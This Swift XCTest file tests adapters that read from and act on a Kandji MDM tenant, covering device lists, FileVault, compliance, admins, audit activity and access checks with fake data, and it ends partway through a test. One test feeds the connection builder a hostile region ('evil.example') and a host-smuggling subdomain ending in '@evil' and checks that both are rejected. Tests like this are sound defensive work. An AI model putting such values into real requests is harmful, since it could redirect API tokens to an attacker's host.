// Copyright 2026 Petko D. Petkov (pdp)
// SPDX-License-Identifier: PolyForm-Noncommercial-1.0.0

import Foundation
import NoodleCore
import NoodleToolConnections
@testable import PionCore
import XCTest

/// Every request is checked against Pion's own document of the Iru Endpoint (Kandji) API reference, and every answer
/// the stand-in gives is first checked against it, so a field or parameter the reference does not document fails here.
final class KandjiTests: XCTestCase {
    private let kandji = try! Kandji.preset.makeConnection(name: "Kandji", values: ["subdomain": "kestrel", "region": "api.kandji.io"])
    private func tool(_ name: String) throws -> OperationAdapter { try XCTUnwrap(PionAdapters.all[name] as? OperationAdapter, "no \(name) adapter") }
    private var detection: OperationAdapter { get throws { try tool("kandji") } }
    private var audit: OperationAdapter { get throws { try tool("kandji-audit") } }
    private var containment: OperationAdapter { get throws { try tool("kandji-containment") } }
    private let contract = try! ProviderContract("kandji")
    /// The v2 API, which a token may be let read what is on the Macs through instead.
    private let contract2 = try! ProviderContract("kandji-v2")

    private func days(ago days: Double) -> String { ISO8601DateFormatter().string(from: Date().addingTimeInterval(-days * 86_400)) }

    private let kim: [String: Any] = ["id": "5344c996-8823-4b37-8d6e-8515fc7c3a0a", "name": "Kim Lee", "email": "kim@kestrel.example"]

    /// A device as the device list gives it, with every field the tools read.
    private func device(_ id: String, name: String, serial: String, platform: String = "Mac", model: String = "MacBook Pro (14-inch, 2024)",
                        version: String = "15.6.1", checkIn: Double = 1, user: Any? = nil, agent: Bool = true, missing: Bool = false,
                        lost: String = "", blueprint: String = "Engineering") -> [String: Any] {
        ["device_id": id, "device_name": name, "model": model, "serial_number": serial, "platform": platform, "os_version": version,
         "last_check_in": days(ago: checkIn), "user": user ?? kim, "asset_tag": "", "blueprint_id": "bp-" + blueprint.lowercased(),
         "blueprint_name": blueprint, "mdm_enabled": true, "agent_installed": agent, "is_missing": missing,
         "first_enrollment": "2025-03-04 09:00:00.000000+00:00", "lost_mode_status": lost]
    }

    private func answer(_ service: FakeService, _ path: String, _ payload: Any) throws {
        service.answers["/api/v1" + path] = (200, try contract.openAPIResponse("GET", path, payload))
    }

    private func checkRequests(_ service: FakeService, file: StaticString = #filePath, line: UInt = #line) {
        XCTAssertFalse(service.requests.isEmpty, file: file, line: line)
        for request in service.requests {
            XCTAssertEqual(request.url?.host, "kestrel.api.kandji.io", file: file, line: line)
            XCTAssertEqual(request.httpMethod, "GET", file: file, line: line)
            let contract = request.url?.path.hasPrefix("/api/v2/") == true ? contract2 : contract
            XCTAssertNoThrow(try contract.validateOpenAPIRequest(request), request.url?.absoluteString ?? "", file: file, line: line)
        }
    }

    func testATenantIsReachedAtItsOwnAPIAddress() throws {
        XCTAssertEqual(kandji.endpoint.absoluteString, "https://kestrel.api.kandji.io/api/v1")
        XCTAssertEqual(kandji.adapter, "kandji")
        let eu = try Kandji.preset.makeConnection(name: "EU", values: ["subdomain": "kestrel", "region": "api.eu.kandji.io"])
        XCTAssertEqual(eu.endpoint.absoluteString, "https://kestrel.api.eu.kandji.io/api/v1")
        let iru = try Kandji.preset.makeConnection(name: "Iru", values: ["subdomain": "kestrel", "region": "api.iru.com"])
        XCTAssertEqual(iru.endpoint.host, "kestrel.api.iru.com")
        for (subdomain, region) in [("kestrel/x", "api.kandji.io"), ("", "api.kandji.io"), ("kestrel", "evil.example"), ("kestrel.api.kandji.io@evil", "api.kandji.io")] {
            XCTAssertThrowsError(try Kandji.preset.makeConnection(name: "Bad", values: ["subdomain": subdomain, "region": region]), "\(subdomain) \(region)")
        }
    }

    /// Detection looks for what should not be there, Audit reads how devices are set up, and Containment acts; each is
    /// added with a token of its own, so its setup names only the permissions its own operations need.
    func testKandjiIsThreeToolsEachWithATokenOfItsOwn() async throws {
        let expected: [(name: String, adapter: String, tools: Set<String>)] = [
            ("Kandji Detection", "kandji", ["security-alerts", "devices", "device", "startup-items", "apps", "system-extensions", "app-permissions", "local-users", "threats",
                                            "behavioral-detections", "vulnerabilities", "fleet-records", "activity", "check-access"]),
            ("Kandji Audit", "kandji-audit", ["devices", "device", "compliance", "security-settings", "app-permissions", "local-users", "vulnerabilities",
                                              "admins", "fleet-records", "activity", "check-access"]),
            ("Kandji Containment", "kandji-containment", ["device", "lock-device", "shut-down-device", "enable-lost-mode", "disable-lost-mode",
                                                          "disable-remote-desktop", "enable-remote-desktop", "action-status", "check-access"]),
        ]
        XCTAssertFalse(PionCatalogue.entries.contains { $0.name == "Kandji" }, "the one tool is now three")
        for (name, adapter, operations) in expected {
            let entry = try XCTUnwrap(PionCatalogue.entries.first { $0.name == name }, name)
            XCTAssertEqual(entry.adapter, adapter)
            XCTAssertEqual(entry.setup.count, 4, name)
            let data = try await tool(adapter).tools(for: kandji)
            let tools = try XCTUnwrap((JSONSerialization.jsonObject(with: data) as? [String: Any])?["tools"] as? [[String: Any]])
            XCTAssertEqual(Set(tools.compactMap { $0["name"] as? String }), operations, name)
            XCTAssertEqual(tools.count, operations.count, "\(name) offers a name twice")
            let reads: Set<String> = ["device", "action-status", "check-access"]
            for listed in tools {
                let operation = listed["name"] as? String ?? "", hints = listed["annotations"] as? [String: Bool]
                let acts = adapter == "kandji-containment" && !reads.contains(operation)
                XCTAssertEqual(hints?["readOnlyHint"], !acts, "\(name) \(operation)")
                if acts { XCTAssertEqual(hints?["destructiveHint"], true, "\(operation) must wait for approval") }
            }
        }
        func permissions(_ name: String) throws -> String { try XCTUnwrap(PionCatalogue.entries.first { $0.name == name }).setup[2] }
        for permission in ["Device list", "Launch Agents and Daemons", "Applications", "System Extensions", "Transparency database", "Local users",
                           "Get Threat Details", "Get Behavioral Detections", "List Vulnerabilities"] {
            XCTAssertTrue(try permissions("Kandji Detection").contains("**\(permission)**"), permission)
        }
        for permission in ["Device list", "Device details", "Device Library Items", "Device Parameters", "List Blueprints", "List Library Items",
                           "Get Library Item Statuses", "List audit events", "List tenant admins", "Startup settings", "Applications", "FileVault", "Desktop and Screensaver",
                           "Certificates", "Installed profiles", "Device information", "Activation lock", "Kernel Extensions"] {
            XCTAssertTrue(try permissions("Kandji Audit").contains("**\(permission)**"), permission)
        }
        for permission in ["Device list", "Lock Device", "Shutdown", "Enable Lost Mode", "Remote Desktop"] {
            XCTAssertTrue(try permissions("Kandji Containment").contains("**\(permission)**"), permission)
        }
        for name in ["Kandji Detection", "Kandji Audit"] { XCTAssertFalse(try permissions(name).contains("**Lock Device**"), name) }
        XCTAssertFalse(try permissions("Kandji Containment").contains("Transparency"))
    }

    func testFleetRecordsMatchesEachToolsSetupAndAccessCheck() async throws {
        for (adapter, tool, permissions) in [(try detection, Kandji.preset, Kandji.detectionPermissions), (try audit, Kandji.audit, Kandji.auditPermissions)] {
            let data = try await adapter.tools(for: kandji)
            let tools = try XCTUnwrap((JSONSerialization.jsonObject(with: data) as? [String: Any])?["tools"] as? [[String: Any]])
            let records = try XCTUnwrap(tools.first { $0["name"] as? String == "fleet-records" })
            let schema = try XCTUnwrap(records["inputSchema"] as? [String: Any])
            let properties = try XCTUnwrap(schema["properties"] as? [String: [String: Any]])
            let offered = try XCTUnwrap(properties["category"]?["enum"] as? [String])
            let expected = permissions.compactMap(\.category)
            XCTAssertEqual(offered, expected.map { $0.replacingOccurrences(of: "_", with: "-") }.sorted(), tool.name)
            let service = FakeService()
            try answer(service, "/devices", [[String: Any]]())
            for category in expected {
                refuse(service, category)
                service.answers["/api/v2/prism/" + category.replacingOccurrences(of: "_", with: "-")] = (403, "{}")
            }
            let access = try await callTool(adapter, "check-access", "{}", on: service, in: kandji)
            XCTAssertTrue(access.text.contains(tool.name + " token"), tool.name)
            let setup = tool.setup.joined(separator: "\n")
            XCTAssertTrue(setup.contains("**Edit**"), tool.name)
            XCTAssertTrue(setup.contains("Vulnerability Management"), tool.name)
            XCTAssertEqual(setup.contains("Endpoint Detection and Response"), tool.name == "Kandji Detection")
            for permission in Kandji.Permission.allCases where permission.category != nil {
                let included = permissions.contains(permission)
                XCTAssertEqual(setup.contains("**\(permission.rawValue)**"), included, permission.rawValue)
                XCTAssertEqual(access.text.contains("✗ \(permission.rawValue):"), included, permission.rawValue)
            }
        }
    }

    func testDetectionRedirectsAuditCategoriesBeforeReadingTheFleet() async throws {
        let service = FakeService()
        for category in ["certificates", "installed-profiles", "kernel-extensions", "activation-lock", "desktop-and-screensaver", "filevault"] {
            let result = try await callTool(detection, "fleet-records", #"{"category":"\#(category)"}"#, on: service, in: kandji)
            XCTAssertTrue(result.isError)
            XCTAssertTrue(result.text.contains("Kandji Audit"), result.text)
            XCTAssertFalse(result.text.contains("tick"), result.text)
        }
        XCTAssertTrue(service.requests.isEmpty)
        for (adapter, name) in [(try detection, "Kandji Detection"), (try audit, "Kandji Audit")] {
            refuse(service, "launch_agents_and_daemons")
            service.answers["/api/v2/prism/launch-agents-and-daemons"] = (403, "{}")
            let result = try await callTool(adapter, "fleet-records", #"{"category":"launch-agents-and-daemons","serialNumber":"C02XK1ABJG5H"}"#, on: service, in: kandji)
            XCTAssertTrue(result.isError)
            XCTAssertTrue(result.text.contains(name + " token"), result.text)
            XCTAssertTrue(result.text.contains("Launch Agents and Daemons"), result.text)
        }
    }

    func testDevicesCountsEveryDevicePageByPageWithFileVaultAndListsThoseNeedingAttentionFirst() async throws {
        let service = FakeService()
        let healthy = (1...300).map { device("mac-\($0)", name: "MAC-\($0)", serial: "C02HEALTHY\($0)") }
        let lost = device("ios-1", name: "Front desk iPhone", serial: "F2L1", platform: "iPhone", model: "iPhone 15", version: "17.7", checkIn: 45,
                          user: "", agent: false, lost: "ENABLED", blueprint: "Front desk")
        let exposed = device("mac-423", name: "LT-0423", serial: "C02XK1ABJG5H", version: "14.6.1", missing: true)
        // In neither FileVault list: not reported, so never counted as encrypted.
        let silent = device("mac-600", name: "LT-0600", serial: "C02SILENT600")
        service.sequences["/api/v1/devices"] = [
            (200, try contract.openAPIResponse("GET", "/devices", healthy)),
            (200, try contract.openAPIResponse("GET", "/devices", [lost, exposed, silent])),
            (200, try contract.openAPIResponse("GET", "/devices", [exposed])),
            (200, try contract.openAPIResponse("GET", "/devices", healthy)),
            (200, try contract.openAPIResponse("GET", "/devices", [[String: Any]]())),
        ]
        let result = try await callTool(detection, "devices", "{}", on: service, in: kandji)
        XCTAssertFalse(result.isError, result.text)
        XCTAssertTrue(result.text.hasPrefix("303 devices: 302 Mac, 1 iPhone; 303 with MDM enabled; 1 of 302 Macs with FileVault off, 1 not reporting it; 1 without a check-in for 30 days or more; 1 marked missing; 1 in Lost Mode; 1 with no assigned user."), result.text)
        XCTAssertTrue(result.text.contains("Versions: Mac 15.6.1 ×301, Mac 14.6.1 ×1, iPhone 17.7 ×1."), result.text)
        XCTAssertTrue(result.text.contains("Blueprints: Engineering ×302, Front desk ×1."), result.text)
        XCTAssertTrue(result.text.contains("Needing attention (3):\n- Front desk iPhone (F2L1, iPhone 15), iPhone 17.7"), result.text)
        XCTAssertTrue(result.text.contains("- LT-0600 (C02SILENT600, MacBook Pro (14-inch, 2024)), Mac 15.6.1"), result.text)
        XCTAssertTrue(result.text.contains("Engineering, Kim Lee: FileVault state not reported"), result.text)
        XCTAssertTrue(result.text.contains("no check-in for 45 days; Lost Mode enabled; no assigned user"), result.text)
        XCTAssertTrue(result.text.contains("- LT-0423 (C02XK1ABJG5H, MacBook Pro (14-inch, 2024)), Mac 14.6.1"), result.text)
        XCTAssertTrue(result.text.contains("Engineering, Kim Lee: FileVault off; marked missing"), result.text)
        XCTAssertFalse(result.text.contains("MAC-1 "), result.text)
        let structured = try XCTUnwrap(result.structured)
        XCTAssertEqual(structured["read"] as? Int, 303)
        XCTAssertEqual(structured["complete"] as? Bool, true)
        XCTAssertEqual(structured["fileVaultOff"] as? Int, 1)
        XCTAssertEqual(structured["fileVaultUnreported"] as? Int, 1)
        XCTAssertEqual((structured["devices"] as? [[String: Any]])?[1]["serialNumber"] as? String, "C02XK1ABJG5H")

        XCTAssertEqual(service.requests.count, 5)
        checkRequests(service)
        XCTAssertEqual(service.requests.map { queryItems($0)["offset"] }, ["0", "300", "0", "0", "300"])
        XCTAssertEqual(service.requests.map { queryItems($0)["limit"] }, ["300", "300", "300", "300", "300"])
        XCTAssertNil(queryItems(service.requests[0])["platform"])
        XCTAssertEqual(service.requests[2...].map { queryItems($0)["filevault_enabled"] }, ["false", "true", "true"])
        XCTAssertEqual(queryItems(service.requests[2])["platform"], "Mac")

        // One platform, judged against the oldest version the policy allows.
        let fine = device("mac-500", name: "LT-0500", serial: "C02FINE0500", version: "15.6")
        service.sequences["/api/v1/devices"] = [(200, try contract.openAPIResponse("GET", "/devices", [fine, exposed])),
                                                (200, try contract.openAPIResponse("GET", "/devices", [[String: Any]]())),
                                                (200, try contract.openAPIResponse("GET", "/devices", [fine, exposed]))]
        let outdated = try await callTool(detection, "devices", #"{"platform":"Mac","minimumVersion":"15.6.0","show":"outdated"}"#, on: service, in: kandji)
        XCTAssertTrue(outdated.text.hasPrefix("2 Mac devices: 2 with MDM enabled; 0 of 2 Macs with FileVault off;"), outdated.text)
        XCTAssertTrue(outdated.text.contains("; 1 below 15.6.0."), outdated.text)
        XCTAssertTrue(outdated.text.contains("Matching outdated (1):\n- LT-0423"), outdated.text)
        XCTAssertTrue(outdated.text.contains("14.6.1 is below 15.6.0"), outdated.text)
        XCTAssertFalse(outdated.text.contains("- LT-0500"), outdated.text)
        XCTAssertEqual(queryItems(service.requests[5])["platform"], "Mac")
        XCTAssertEqual(service.requests.count, 8)
        checkRequests(service)
    }

    /// The list leaves fields that do not apply to a platform blank; a blank flag is unknown, not a failed read.
    func testABlankFlagInTheDeviceListReadsAsUnknown() throws {
        let listed = try JSONDecoder().decode([Kandji.Listed].self, from: Data(#"[{"device_id":"w1","platform":"Windows","mdm_enabled":"","agent_installed":null,"is_missing":true}]"#.utf8))
        XCTAssertNil(listed[0].mdm_enabled?.value)
        XCTAssertNil(listed[0].agent_installed?.value)
        XCTAssertEqual(listed[0].is_missing?.value, true)
    }

    func testDeviceReadsOneSampledDeviceInFullBySerialNumberOrName() async throws {
        let service = FakeService()
        let kims = device("mac-7", name: "Kim's MacBook Pro", serial: "C02XK1ABJG5H")
        try answer(service, "/devices", [kims, device("mac-8", name: "Kim's old MacBook", serial: "C02XK1ABJG5HX")])
        try answer(service, "/devices/mac-7/details", [
            "general": ["first_enrollment": "2025-03-04 09:00:00.000000+00:00", "last_enrollment": "2026-05-13 20:09:27.374451+00:00", "last_user": "kim",
                        "assigned_user": kim],
            "mdm": ["mdm_enabled": "True", "supervised": "True", "last_check_in": "2026-12-07 12:43:15.675470+00:00"],
            "filevault": ["filevault_enabled": true, "filevault_recoverykey_type": "personal", "filevault_prk_escrowed": true],
            "kandji_agent": ["agent_installed": "True", "last_check_in": days(ago: 0.1), "agent_version": "4.5.9 (5160)"],
            "users": ["regular_users": [["username": "kim", "admin": "No"], ["username": "itadmin", "admin": "Yes"]]],
            "installed_profiles": [["name": "MDM Profile", "identifier": "com.kandji.profile.mdmprofile", "install_date": "2025-03-04 09:00:23 +0000"],
                                   ["name": "Screen lock", "identifier": "com.kestrel.screenlock", "install_date": "2025-03-04 09:01:00 +0000"]],
        ])
        try answer(service, "/devices/mac-7/library-items", ["library_items": [
            ["name": "FileVault", "type": "profile", "status": "success", "reported_at": "2026-12-01T08:00:00Z", "last_audit_log": NSNull()],
            ["name": "Zoom", "type": "custom-app", "status": "ERROR", "reported_at": "2026-12-01T08:00:00Z",
             "last_audit_log": "Zoom 5.0 is below the enforced 6.2.\nScript exited with non-zero status."],
        ]])
        try answer(service, "/devices/mac-7/parameters", ["parameters": [
            ["name": "Disable the \"root\" user", "category": "User Accounts & Authentication", "status": "PASS"],
            ["name": "Require a firmware password", "category": "Security", "status": "WARNING"],
        ]])
        let result = try await callTool(detection, "device", #"{"serialNumber":"c02xk1abjg5h"}"#, on: service, in: kandji)
        XCTAssertFalse(result.isError, result.text)
        XCTAssertTrue(result.text.hasPrefix("- Kim's MacBook Pro (C02XK1ABJG5H, MacBook Pro (14-inch, 2024)), Mac 15.6.1"), result.text)
        XCTAssertTrue(result.text.contains("Enrolled 2025-03-04, last 2026-05-13; supervised: yes; agent 4.5.9 (5160)."), result.text)
        XCTAssertTrue(result.text.contains("FileVault on, recovery key escrowed (personal)."), result.text)
        XCTAssertTrue(result.text.contains("Local accounts: kim, itadmin (administrator)."), result.text)
        XCTAssertTrue(result.text.contains("2 profiles: MDM Profile, Screen lock."), result.text)
        XCTAssertTrue(result.text.contains("Library Items: 2, 1 failing:\n  Zoom (custom-app): ERROR 2026-12-01: Zoom 5.0 is below the enforced 6.2."), result.text)
        XCTAssertTrue(result.text.contains("Parameters: 2, 1 failing:\n  Require a firmware password (Security): WARNING"), result.text)
        XCTAssertFalse(result.text.contains("Kim's old MacBook"), result.text)
        let structured = try XCTUnwrap(result.structured)
        XCTAssertEqual(structured["recoveryKeyEscrowed"] as? Bool, true)
        XCTAssertEqual((structured["localAccounts"] as? [[String: Any]])?.last?["admin"] as? Bool, true)
        XCTAssertEqual(((structured["libraryItems"] as? [[String: Any]])?.first)?["name"] as? String, "Zoom")
        XCTAssertEqual(service.requests.count, 4)
        checkRequests(service)
        XCTAssertEqual(queryItems(service.requests.first)["serial_number"], "c02xk1abjg5h")

        // Several devices by one name ask for the serial number; none says so.
        try answer(service, "/devices", [kims, device("mac-9", name: "Kim's MacBook Pro", serial: "C02SECOND")])
        let two = try await callTool(detection, "device", #"{"name":"Kim's MacBook Pro"}"#, on: service, in: kandji)
        XCTAssertTrue(two.text.hasPrefix("2 devices match name Kim's MacBook Pro; ask again by serial number"), two.text)
        XCTAssertEqual(queryItems(service.requests.last)["device_name"], "Kim's MacBook Pro")
        try answer(service, "/devices", [[String: Any]]())
        let none = try await callTool(detection, "device", #"{"serialNumber":"NOPE"}"#, on: service, in: kandji)
        XCTAssertFalse(none.isError)
        XCTAssertEqual(none.text, "Kandji has no device with serial number NOPE.")
        checkRequests(service)

        // Parameters apply only to Macs: an iPhone's are not asked for.
        let phone = FakeService()
        try answer(phone, "/devices", [device("ios-1", name: "Front desk iPhone", serial: "F2L1", platform: "iPhone", model: "iPhone 15", version: "17.7")])
        try answer(phone, "/devices/ios-1/details", ["general": ["last_user": "kim"], "mdm": ["supervised": "True"]])
        try answer(phone, "/devices/ios-1/library-items", ["library_items": [["name": "Wi-Fi", "type": "profile", "status": "success"]]])
        let iPhone = try await callTool(detection, "device", #"{"serialNumber":"F2L1"}"#, on: phone, in: kandji)
        XCTAssertFalse(iPhone.isError, iPhone.text)
        XCTAssertTrue(iPhone.text.contains("\nLibrary Items: 1, 0 failing.\nParameters: only Macs have them."), iPhone.text)
        XCTAssertFalse(iPhone.text.contains("FileVault"), iPhone.text)
        XCTAssertFalse(phone.requests.contains { $0.url?.path.hasSuffix("/parameters") == true })
        XCTAssertEqual(phone.requests.count, 3)
        checkRequests(phone)
    }

    func testComplianceCountsEachBlueprintsLibraryItemsAndNamesTheDevicesFailingThem() async throws {
        let service = FakeService()
        let engineering = ["id": "bp-eng", "name": "Engineering"], sales = ["id": "bp-sales", "name": "Sales"], lab = ["id": "bp-lab", "name": "Lab"]
        func status(_ device: String, _ name: String, _ blueprint: [String: String], _ value: String, log: String? = nil) -> [String: Any] {
            ["computer": ["id": device, "name": name], "blueprint": blueprint, "status": value,
             "reported_at": log.map { _ in "2026-12-01T08:00:00Z" as Any } ?? NSNull(), "last_audit_log": log.map { $0 as Any } ?? NSNull()]
        }
        try answer(service, "/blueprints", ["count": 2, "next": NSNull(), "previous": NSNull(), "results": [
            ["id": "bp-eng", "name": "Engineering", "computers_count": 3], ["id": "bp-sales", "name": "Sales", "computers_count": 1]]])
        try answer(service, "/blueprints/bp-eng/list-library-items", ["count": 2, "next": NSNull(), "previous": NSNull(), "results": [
            ["id": "li-fv", "name": "FileVault policy"], ["id": "li-zoom", "name": "Zoom"]]])
        try answer(service, "/blueprints/bp-sales/list-library-items", ["count": 1, "next": NSNull(), "previous": NSNull(), "results": [
            ["id": "li-fv", "name": "FileVault policy"]]])
        try answer(service, "/library/library-items/li-fv/status", ["count": 4, "next": NSNull(), "previous": NSNull(), "results": [
            status("d1", "Dev One", engineering, "PASS"), status("d2", "Dev Two", engineering, "ERROR", log: "FileVault is off.\nDetails follow."),
            status("d3", "Sam's Mac", sales, "failed"), status("d9", "Lab Mac", lab, "ERROR", log: "Lab only."),
        ]])
        try answer(service, "/library/library-items/li-zoom/status", ["count": 3, "next": NSNull(), "previous": NSNull(), "results": [
            status("d1", "Dev One", engineering, "PENDING"), status("d2", "Dev Two", engineering, "ERROR", log: "Zoom 5.0 is below 6.2."),
            status("d5", "Dev Five", engineering, "INCOMPATIBLE"), status("d6", "Dev Six", engineering, "INSTALLING"),
            status("d7", "Dev Seven", engineering, "CACHED"),
        ]])
        let result = try await callTool(audit, "compliance", "{}", on: service, in: kandji)
        XCTAssertFalse(result.isError, result.text)
        XCTAssertTrue(result.text.hasPrefix("2 Blueprints (Engineering, 3 devices; Sales, 1 device), 2 Library Items: 2 devices failing at least one."), result.text)
        XCTAssertTrue(result.text.contains("\n- FileVault policy: 2 failing, 1 passing, 0 pending, 0 available, excluded or incompatible\n- Zoom: 1 failing, 0 passing, 3 pending, 1 available, excluded or incompatible"), result.text)
        XCTAssertTrue(result.text.contains("Failing devices (2):\n- Dev Two: FileVault policy: ERROR 2026-12-01: FileVault is off.; Zoom: ERROR 2026-12-01: Zoom 5.0 is below 6.2.\n- Sam's Mac: FileVault policy: failed"), result.text)
        XCTAssertFalse(result.text.contains("Lab Mac"), result.text)
        XCTAssertEqual(result.structured?["failingDevices"] as? Int, 2)
        XCTAssertEqual(service.requests.count, 5)
        checkRequests(service)
        XCTAssertEqual(queryItems(service.requests.first)["limit"], "300")
        XCTAssertNil(queryItems(service.requests.first)["name"])
        XCTAssertEqual(queryItems(service.requests.last)["limit"], "300")

        // One Blueprint by name counts only its own devices; none matching says so.
        try answer(service, "/blueprints", ["count": 1, "next": NSNull(), "previous": NSNull(), "results": [["id": "bp-sales", "name": "Sales", "computers_count": 1]]])
        let one = try await callTool(audit, "compliance", #"{"blueprint":"Sales"}"#, on: service, in: kandji)
        XCTAssertTrue(one.text.hasPrefix("1 Blueprint (Sales, 1 device), 1 Library Item: 1 device failing at least one."), one.text)
        XCTAssertFalse(one.text.contains("Dev Two"), one.text)
        XCTAssertEqual(queryItems(service.requests.first { $0.url?.path == "/api/v1/blueprints" && queryItems($0)["name"] != nil })["name"], "Sales")
        try answer(service, "/blueprints", ["count": 0, "next": NSNull(), "previous": NSNull(), "results": [[String: Any]]()])
        let none = try await callTool(audit, "compliance", #"{"blueprint":"Kim's team"}"#, on: service, in: kandji)
        XCTAssertEqual(none.text, "Kandji has no Blueprint whose name contains Kim's team.")
        XCTAssertEqual(queryItems(service.requests.last)["name"], "Kim's team")
        checkRequests(service)
    }

    func testAdminsAndActivityShowWhoAdministersTheTenantAndWhatTheyChanged() async throws {
        let service = FakeService()
        let ada: [String: Any] = ["id": "adm-1", "email": "ada@kestrel.example", "first_name": "Ada", "last_name": "Smith", "role": "admin",
                                  "is_active": true, "created_at": "2026-06-15T12:34:56.789012+00:00", "updated_at": "2026-06-15T12:34:56.789012+00:00"]
        let bo: [String: Any] = ["id": "adm-3", "email": "bo@kestrel.example", "first_name": "Bo", "last_name": "Chen", "role": "auditor",
                                 "is_active": false, "created_at": "2026-01-02T08:00:00+00:00", "updated_at": "2026-11-02T08:00:00+00:00"]
        service.sequences["/api/v1/admins"] = [
            (200, try contract.openAPIResponse("GET", "/admins", ["next": "https://kestrel.api.kandji.io/api/v1/admins?cursor=cD0yOTE0Mw%3D%3D", "previous": NSNull(), "results": [ada]])),
            (200, try contract.openAPIResponse("GET", "/admins", ["next": NSNull(), "previous": NSNull(), "results": [bo]])),
        ]
        let admins = try await callTool(audit, "admins", "{}", on: service, in: kandji)
        XCTAssertFalse(admins.isError, admins.text)
        XCTAssertTrue(admins.text.hasPrefix("2 admins: 1 admin, 1 auditor; 1 inactive."), admins.text)
        XCTAssertTrue(admins.text.contains("\n- Ada Smith <ada@kestrel.example>, admin, added 2026-06-15\n- Bo Chen <bo@kestrel.example>, auditor, inactive, added 2026-01-02"), admins.text)
        XCTAssertEqual(service.requests.map { queryItems($0)["cursor"] }, [nil, "cD0yOTE0Mw=="])
        XCTAssertEqual(queryItems(service.requests.first)["sizePerPage"], "300")
        checkRequests(service)

        let activity = FakeService()
        try answer(activity, "/audit/events", ["next": NSNull(), "previous": NSNull(), "results": [
            ["id": "01J1", "action": "update", "occurred_at": "2026-12-07T16:29:55.253454Z", "actor_id": "adm-1", "actor_type": "user",
             "target_id": "bp-eng", "target_type": "blueprint", "target_component": "library_items",
             "new_state": ["name": "Engineering", "library_items_added": [["id": "li-zoom", "name": "Zoom"]]]],
            ["id": "01J2", "action": "delete", "occurred_at": "2026-12-06T09:00:00.000000Z", "actor_id": "adm-2", "actor_type": "user",
             "target_id": "tok-1", "target_type": "api_token", "target_component": "", "new_state": NSNull()],
            ["id": "01J3", "action": "create", "occurred_at": "2026-12-05T09:00:00.000000Z", "actor_id": "adm-1", "actor_type": "user",
             "target_id": "li-1", "target_type": "library_item", "target_component": "", "new_state": ["name": 5]],
        ]])
        try answer(activity, "/admins", ["next": NSNull(), "previous": NSNull(), "results": [ada]])
        let events = try await callTool(detection, "activity", "{}", on: activity, in: kandji)
        XCTAssertFalse(events.isError, events.text)
        XCTAssertTrue(events.text.hasPrefix("3 events in the last 7 days.\nBy kind: create library_item ×1, delete api_token ×1, update blueprint ×1."), events.text)
        XCTAssertTrue(events.text.contains("\n- 2026-12-07 16:29:55 Ada Smith <ada@kestrel.example>: update blueprint Engineering (library_items)"), events.text)
        XCTAssertTrue(events.text.contains("\n- 2026-12-06 09:00:00 adm-2: delete api_token\n"), events.text)
        XCTAssertTrue(events.text.contains("Ada Smith <ada@kestrel.example>: create library_item"), events.text)
        let request = try XCTUnwrap(activity.requests.first { $0.url?.path == "/api/v1/audit/events" })
        XCTAssertEqual(queryItems(request)["limit"], "100")
        XCTAssertEqual(queryItems(request)["sort_by"], "-occurred_at")
        XCTAssertNotNil(queryItems(request)["start_date"].flatMap(ServiceAlert.time))
        checkRequests(activity)

        // Without leave to list admins, activity still reads, naming actors by ID.
        activity.answers["/api/v1/admins"] = (403, #"{"detail":"You do not have permission to perform this action."}"#)
        let unnamed = try await callTool(detection, "activity", #"{"days":30,"limit":2}"#, on: activity, in: kandji)
        XCTAssertFalse(unnamed.isError, unnamed.text)
        XCTAssertTrue(unnamed.text.contains("adm-1: update blueprint Engineering"), unnamed.text)
        XCTAssertEqual(queryItems(activity.requests.last { $0.url?.path == "/api/v1/audit/events" })["limit"], "2")
        checkRequests(activity)
    }

    func testCheckAccessTriesEachPermissionOnce() async throws {
        let service = FakeService()
        try answer(service, "/devices", [device("mac-7", name: "MAC-7", serial: "C02SEVEN")])
        try answer(service, "/devices/mac-7/details", ["general": ["last_user": "kim"], "filevault": ["filevault_enabled": true]])
        try answer(service, "/devices/mac-7/library-items", ["library_items": [[String: Any]]()])
        try answer(service, "/devices/mac-7/parameters", ["parameters": [[String: Any]]()])
        try answer(service, "/blueprints", ["count": 2, "next": NSNull(), "previous": NSNull(), "results": [["id": "bp-eng", "name": "Engineering"]]])
        try answer(service, "/blueprints/bp-eng/list-library-items", ["count": 2, "next": NSNull(), "previous": NSNull(), "results": [["id": "li-fv", "name": "FileVault"]]])
        try answer(service, "/library/library-items/li-fv/status", ["count": 3, "next": "https://kestrel.api.kandji.io/api/v1/library/library-items/li-fv/status?limit=1&offset=1",
                                                                     "previous": NSNull(), "results": [["status": "PASS", "computer": ["id": "mac-7", "name": "MAC-7"]]]])
        try answer(service, "/audit/events", ["next": NSNull(), "previous": NSNull(), "results": [[String: Any]]()])
        try answer(service, "/admins", ["next": NSNull(), "previous": NSNull(), "results": [[String: Any]]()])
        for category in Kandji.Permission.allCases.compactMap(\.category) { try answer(service, "/prism/" + category, page([])) }
        try answer(service, "/vulnerability-management/vulnerabilities", ["total": 1, "size": 1, "results": [["cve_id": "CVE-2026-1111"]]])
        try answer(service, "/vulnerability-management/vulnerabilities/CVE-2026-1111/devices", ["total": 0, "page": 1, "size": 1, "results": [[String: Any]]()])
        let access = try await callTool(audit, "check-access", "{}", on: service, in: kandji)
        XCTAssertFalse(access.isError, access.text)
        for line in ["· Kandji Audit token at kestrel.api.kandji.io.", "✓ Devices (Device list): devices can be listed", "✓ Device details (Device details): read for one device",
                     "✓ Device Library Items (Device Library Items): read for one device", "✓ Device Parameters (Device Parameters): read for one device",
                     "✓ Blueprints (List Blueprints): 2 Blueprints", "✓ A Blueprint's Library Items (List Library Items): 2 Library Items on one Blueprint",
                     "✓ Library Item status (Get Library Item Statuses): statuses on 3 devices for one item", "✓ Audit log (List audit events): events can be read",
                     "✓ Admins (List tenant admins): admins can be listed", "✓ Startup settings: can be read", "✓ Local users: can be read",
                     "✓ List Vulnerabilities: vulnerabilities can be read", "✓ List Affected Devices: read for one CVE", "· Kandji does not say which permissions a token holds"] {
            XCTAssertTrue(access.text.contains(line), line + "\n" + access.text)
        }
        XCTAssertFalse(access.text.contains("✗"), access.text)
        XCTAssertEqual(service.requests.count, 26)
        checkRequests(service)
        XCTAssertEqual(queryItems(service.requests.first)["limit"], "1")
    }

    /// A tenant without Iru EDR is refused just as a token without the permission is, so Detection's check names both.
    func testDetectionsCheckAccessSaysEDRMayNotBeBought() async throws {
        let service = FakeService()
        try answer(service, "/devices", [[String: Any]]())
        try answer(service, "/prism/launch_agents_and_daemons", page([]))
        service.answers["/api/v1/threat-details"] = (403, #"{"detail":"You do not have permission to perform this action."}"#)
        let access = try await callTool(detection, "check-access", "{}", on: service, in: kandji)
